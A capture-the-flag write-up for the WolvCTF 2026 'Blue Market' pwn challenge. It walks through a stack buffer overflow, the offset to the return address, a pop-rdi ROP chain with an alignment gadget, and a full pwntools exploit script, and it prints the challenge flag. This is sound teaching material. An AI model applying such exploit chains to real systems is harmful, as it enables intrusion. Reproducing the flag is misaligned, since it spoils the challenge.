---
title: Blue Market - Stack Overflow to ret2win
tags:
  - ctf
  - pwn
  - stack-overflow
  - ret2win
  - wolvctf
status: complete
updated: 2026-11-22
---

# 03 - Blue Market

**Service:** `nc blue-market.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (5).gz` → `chal`
**Flag:** `wctf{bluem4rket_4qtb786aidwh1etd}`

> [!abstract] One-line summary
> A 64-byte stack buffer is filled with 256 bytes; we return into `pop rdi; ret`, set `rdi = 0xc0ffee`, and call the hidden `managerOverride` function that prints the flag.

## 1. Recon

```bash
$ file chal
ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped

$ checksec --file=chal
RELRO           STACK CANARY      NX            PIE
Partial RELRO   No canary found   NX enabled    No PIE
```

No canary + no PIE is the friendliest possible setup for a stack overflow: we can overwrite the return address and we know exactly which addresses to write.

Symbols reveal the story:

```text
401182  restock_helper       <- suspicious tiny function
401184  managerOverride      <- the target
401287  checkout             <- the vulnerable function
4012c6  main
```

## 2. Thought process

1. `managerOverride` sounds like a "win" function. Let's read it before touching `checkout`.
2. It takes one argument. What argument? The disassembly tells us.
3. `checkout` reads input. How much, and where?

## 3. Reading `managerOverride`

```asm
40118f  mov [rbp-0x138], rdi          ; save argument
401196  movabs rax, 0x7478742e67616c66 ; "flag.txt" as 8 bytes
4011a0  mov [rbp-0x21], rax
4011a4  mov byte [rbp-0x19], 0
4011a8  mov rax, [rbp-0x138]
4011af  xor rax, 0xc0ffee             ; key = argument ^ 0xc0ffee
4011b5  mov [rbp-0x10], rax

; loop i = 0..7:
;   byte[i] ^= (key >> (i*8)) & 0xff

401201  cmp QWORD [rbp-0x138], 0xc0ffee
401208  je  40121a                    ; accepted
40120e  puts("Invalid override code. Transaction not voided.")
```

The XOR loop looks scary but it is simple: the program builds a decoding key from our argument. If we pass **exactly `0xc0ffee`**, then `key = 0xc0ffee ^ 0xc0ffee = 0`, so XORing every byte of `"flag.txt"` with zero leaves the filename unchanged. Any other argument both fails the check *and* garbles the filename - a double red herring.

Accepted path:

```asm
fopen("flag.txt", "r")
fgets(buf, 0x100, f)
printf("Override accepted. %s", buf)
exit(0)
```

> [!note] Why `exit(0)` matters
> Because the function exits instead of returning, we do not need to build a chain after it. Once we reach it, the process prints the flag and stops.

## 4. Reading `checkout`

```asm
401287 <checkout>:
  push rbp
  mov  rbp, rsp
  sub  rsp, 0x40
  ...
  lea  rax, [rbp-0x40]     ; buf
  mov  edx, 0x100          ; count = 256
  mov  rsi, rax
  mov  edi, 0              ; stdin
  call read
  puts("Item not recognized. Please see an attendant.")
  leave
  ret
```

Stack at the moment of `read`:

```text
rbp+0x08  return address    <- 72 bytes from buf
rbp+0x00  saved rbp         <- 64 bytes from buf
rbp-0x40  buf[0]            <- read starts here
```

**Offset to RIP = 0x40 + 8 = 0x48 = 72 bytes.**

## 5. The gadget

```asm
401182 <restock_helper>:
  pop rdi
  ret
```

A perfect `pop rdi; ret` - exactly what we need to set the first argument before calling `managerOverride`.

## 6. Building the chain

```text
'A' * 0x40          fill the buffer
'B' * 8             overwrite saved rbp
0x401182            pop rdi ; ret
0xc0ffee            value popped into rdi
0x401183            ret  (stack alignment, see below)
0x401184            managerOverride
```

The extra `ret` at `0x401183` (the second half of `pop rdi; ret`) is needed because entering `managerOverride` via `ret` leaves `rsp` misaligned by 8; glibc's `fopen`/`printf` then crash on `movaps`. Locally the exploit worked without it; remotely it silently died. This is a classic "works locally, fails remotely" alignment issue.

## 7. Full PoC

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

HOST = 'blue-market.wolvctf-2026.kctf.cloud'
PORT = 1337

POP_RDI = 0x401182
RET     = 0x401183
MANAGER_OVERRIDE = 0x401184
MAGIC   = 0xc0ffee

io = remote(HOST, PORT)
io.recvuntil(b'Scan an item (enter item code): ')

payload  = b'A' * 0x40          # buffer at rbp-0x40
payload += b'B' * 8             # saved rbp
payload += p64(POP_RDI)
payload += p64(MAGIC)
payload += p64(RET)             # 16-byte alignment
payload += p64(MANAGER_OVERRIDE)

io.send(payload)
print(io.recvall(timeout=5).decode())
```

## 8. Output

```text
Item not recognized. Please see an attendant.
Override accepted. wctf{bluem4rket_4qtb786aidwh1etd}
```

> [!tip] Why the "Item not recognized" line still appears
> `checkout` prints that message *before* it returns. The ROP chain runs after the return, so both messages appear in order.

## 9. Lessons

- A "weird" encoding loop can be a no-op for the correct input. **Solve the math before assuming it matters.**
- `pop rdi; ret` is the most common gadget in pwn. Recognize it in any function prologue/epilogue.
- Stack alignment is invisible until glibc crashes. Keep a spare `ret` gadget in your back pocket.

## Next

[[04 - Blue Bus]] - the same idea, but the target function takes no argument at all.
